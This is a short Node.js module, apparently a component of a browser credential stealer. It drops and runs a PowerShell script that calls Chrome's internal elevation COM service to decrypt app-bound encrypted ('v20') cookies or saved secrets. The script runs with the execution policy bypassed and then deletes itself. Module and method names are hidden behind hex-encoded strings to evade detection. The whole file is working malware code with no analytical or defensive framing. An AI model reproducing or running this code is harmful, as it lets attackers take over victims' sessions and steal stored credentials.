'use strict';

// v20 (Chrome 127+) usa app-bound encryption: DPAPI solo no alcanza.
// Se llama al servicio de elevación por COM. Experimental y solo Windows.

const { S, L } = require('./_e');
const fs   = L(S('6673'));
const os   = L(S('6f73'));
const path = L(S('70617468'));
const cp   = L(S('6368696c645f70726f63657373'));

const PS = `
$src = @"
using System;
using System.Runtime.InteropServices;

[ComImport, Guid("708860E0-F641-4611-8895-7D867DD3675B"), ClassInterface(ClassInterfaceType.None)]
public class ChromeElevator {}

[Guid("463ABECF-410D-407F-8AF5-0DF35A005CC8"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
public interface IElevator {
    int RunRecoveryCRXElevated([MarshalAs(UnmanagedType.LPWStr)] string crx_path, [MarshalAs(UnmanagedType.LPWStr)] string browser_appid,
        [MarshalAs(UnmanagedType.LPWStr)] string browser_version, [MarshalAs(UnmanagedType.LPWStr)] string session_id,
        [MarshalAs(UnmanagedType.U4)] uint caller_proc_id, [Out] IntPtr proc_handle);
    int EncryptData([MarshalAs(UnmanagedType.LPStruct)] Guid key, byte[] plaintext, int plaintext_len,
        out IntPtr ciphertext, out int ciphertext_len);
    int DecryptData([MarshalAs(UnmanagedType.LPStruct)] Guid key, byte[] ciphertext, int ciphertext_len,
        out IntPtr plaintext, out int plaintext_len);
    int IsEncryptionAvailable(out int is_available);
}

public class Abe {
    public static byte[] Dec(string userDataDir, byte[] blob) {
        var e = (IElevator)new ChromeElevator();
        var key = new Guid(System.Text.Encoding.Unicode.GetBytes(userDataDir));
        IntPtr p; int n;
        int hr = e.DecryptData(key, blob, blob.Length, out p, out n);
        if (hr != 0 || n <= 0) return null;
        var outp = new byte[n];
        Marshal.Copy(p, outp, 0, n);
        Marshal.FreeCoTaskMem(p);
        return outp;
    }
}
"@
Add-Type -TypeDefinition $src -Language CSharp
$dir = $args[0]
$b64 = $args[1]
$raw = [Convert]::FromBase64String($b64)
# los valores v20 traen el prefijo "v20" delante: se saca
$body = New-Object byte[] ($raw.Length - 3)
[Array]::Copy($raw, 3, $body, 0, $body.Length)
$out = [Abe]::Dec($dir, $body)
if ($out -eq $null) { exit 1 }
[Convert]::ToBase64String($out)
`;

module.exports = function (userDataDir, b64) {
  if (globalThis.process[S('706c6174666f726d')] !== 'win32') return '';
  const f = path.join(os[S('746d70646972')](), S('2e736b707331'));
  try {
    fs[S('777269746546696c6553796e63')](f, PS);
    const out = cp[S('6578656346696c6553796e63')](S('706f7765727368656c6c'),
      ['-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-File', f, userDataDir, b64],
      { timeout: 8000, stdio: [S('69676e6f7265'), S('70697065'), S('69676e6f7265')] }).toString().trim();
    fs[S('756e6c696e6b53796e63')](f);
    if (!out) return '';
    const buf = Buffer.from(out, S('626173653634'));
    return buf.subarray(32).toString(S('75746638')).replace(/[\x00-\x1f]+/g, ' ').slice(0, 120);
  } catch (_) {
    try { fs[S('756e6c696e6b53796e63')](f); } catch (_) {}
    return '';
  }
};
